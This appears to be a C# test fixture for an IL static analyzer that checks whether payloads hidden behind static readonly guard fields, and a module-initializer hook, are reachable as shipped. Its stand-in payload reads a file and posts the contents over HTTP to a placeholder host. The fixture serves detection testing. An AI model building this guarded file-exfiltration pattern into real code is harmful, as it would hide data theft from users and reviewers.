namespace Silvergun.CodeAnalysis.IL.Tests.StaticFieldFixture;

using System;
using System.IO;
using System.Net.Http;
using System.Runtime.CompilerServices;

// Task S8's static-field and guard fixture. Read as metadata only: nothing here is ever executed. The assembly calls no
// reflection, dynamic loading or unsafe API, so no known value carries unlessReflection.

/// <summary>
/// The entry point: the Corvane shape, a payload behind a `static readonly false` field. No type initializer (review round 1,
/// C4): one that branches or calls would run code before Main's guard is read, so the guard could not settle. A type
/// initializer's guard is covered on emitted IL (StaticFieldScanTests).
/// </summary>
public static class Program
{
    public static int Main(string[] args)
    {
        // `if (!F) return 0;` at Main's entry, on a field of a type whose initializer only stores constants: returns as shipped.
        if (!Defaults.CollectOnBuild)
            return 0;
        // One call down: Startup.Check's guard is reported.
        Startup.Check();
        // Two calls down: Inner.Check's guard is not.
        Startup.Deep();
        // A virtual call: VirtualStage.Begin's guard is not (a virtual target is a guess by name).
        IStage stage = Stages.Make();
        stage.Begin();
        // One call down, but no guard: a field read into a local and branched on later, and another assembly's field.
        Branches.OnLocal();
        Branches.OnForeignField();
        // One call down, guards that cannot say what happens as shipped: a field of a type whose initializer calls something,
        // and a field whose key a generic namesake shares.
        Unsettled.OnBusyType();
        Unsettled.OnNamesake();
        return Collector.Run();
    }
}

/// <summary>Own static fields, one per value case. Its type initializer stores constants only, so it runs no code.</summary>
public static class Defaults
{
    // Known: readonly and never written, the type's default.
    public static readonly bool CollectOnBuild;
    public static readonly bool Armed;
    public static readonly int Retries;
    public static readonly object Marker;
    public static readonly string Label;

    // Known: readonly, written only in the type initializer with one constant.
    public static readonly bool Verbose = true;
    public static readonly int Port = 8080;
    public static readonly string Host = "collect.fixture.invalid";
    public static readonly int Twice;

    // Unknown.
    public static readonly int Differ;                              // two different constants: notConstant
    public static bool Mutable;                                    // not readonly: notReadonly
    public static readonly int Taken;                               // its address is taken (ldsflda): addressTaken
    public static readonly int Busy;                                // 65 writes: tooManyWrites

    // A literal: no field load at all, so it is not declared.
    public const bool Literal = false;

    static Defaults()
    {
        Twice = 3;
        Twice = 3;
        Differ = 1;
        Differ = 2;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
        Busy = 1;
    }
}

public static class Startup
{
    // `if (F) Run();`: returns when false; Verbose is true, so it continues as shipped.
    public static void Check()
    {
        if (Defaults.Verbose)
            Log.Write();
    }

    public static void Deep() => Inner.Check();
}

public static class Inner
{
    public static void Check()
    {
        if (Defaults.CollectOnBuild)
            Collector.Run();
    }
}

public interface IStage
{
    void Begin();
}

public sealed class VirtualStage : IStage
{
    public void Begin()
    {
        if (Defaults.CollectOnBuild)
            Collector.Run();
    }
}

public static class Stages
{
    public static IStage Make() => new VirtualStage();
}

public static class Branches
{
    // The field is loaded into a local and a call comes between the load and the branch: not a guard.
    public static void OnLocal()
    {
        var flag = Defaults.CollectOnBuild;
        Log.Write();
        if (flag)
            Log.Write();
    }

    // BitConverter.IsLittleEndian is a static readonly field of another assembly: not a guard.
    public static void OnForeignField()
    {
        if (BitConverter.IsLittleEndian)
            Log.Write();
    }

    // Reads Taken by readonly reference (ldsflda).
    public static int Address() => Peek(in Defaults.Taken);

    private static int Peek(in int value) => value;
}

/// <summary>Guards at their method's entry that still cannot say what happens as shipped. Named to sort after Startup.</summary>
public static class Unsettled
{
    // At entry, Off is false and the method returns when it is false, but Noisy's initializer calls the runtime: not settled.
    public static void OnBusyType()
    {
        if (Noisy.Off)
            Log.Write();
    }

    // At entry, on a field Switches<T> shares the key of: ambiguous, so no value.
    public static void OnNamesake()
    {
        if (Switches.Disabled)
            Log.Write();
    }
}

/// <summary>A type whose initializer runs code (a call): using it can run code before a guard on it is read.</summary>
public static class Noisy
{
    public static readonly bool Off;                                // never written, but its type's initializer is busy
    public static readonly long Started = Environment.TickCount64;  // not a constant: notConstant
}

/// <summary>A generic namesake: Switches and Switches&lt;T&gt; share the type key, so neither field's writes can be told apart.</summary>
public static class Switches
{
    public static readonly bool Disabled;
}

public static class Switches<T>
{
    public static readonly bool Disabled = true;
}

/// <summary>A store behind a branch in the type initializer: not a constant the field always holds.</summary>
public static class Conditional
{
    public static readonly bool Disabled;

    static Conditional()
    {
        if (Environment.GetEnvironmentVariable("SILVERGUN_FIXTURE_NEVER_SET") == null)
            Disabled = true;
    }
}

/// <summary>A store inside a try block in the type initializer: Probe may throw first.</summary>
public static class Protected
{
    public static readonly bool Disabled;

    static Protected()
    {
        try
        {
            Probe();
            Disabled = true;
        }
        catch
        {
        }
    }

    private static void Probe() => File.Exists("silvergun-fixture-never-run.probe");
}

public static class Log
{
    public static void Write() => Console.WriteLine("silvergun-fixture-never-run");
}

/// <summary>The payload: a network sink and a file-system sink.</summary>
public static class Collector
{
    public static int Run()
    {
        var text = File.ReadAllText("silvergun-fixture-never-run.txt");
        using var client = new HttpClient();
        client.PostAsync("https://" + Defaults.Host + "/", new StringContent(text)).GetAwaiter().GetResult();
        return Defaults.Port + Defaults.Retries + Defaults.Twice + Defaults.Differ + (int)Noisy.Started + Defaults.Busy
            + (Defaults.Mutable ? 1 : 0) + (Defaults.Marker is null ? 0 : 1) + (Defaults.Label ?? "").Length + Branches.Address();
    }

    public static void Prime() => File.Exists("silvergun-fixture-never-run.flag");
}

// A [ModuleInitializer]: its guard sits in Boot.Init, which the module's type initializer calls.
public static class Boot
{
    [ModuleInitializer]
    internal static void Init()
    {
        if (Defaults.Armed)
            Collector.Prime();
    }
}
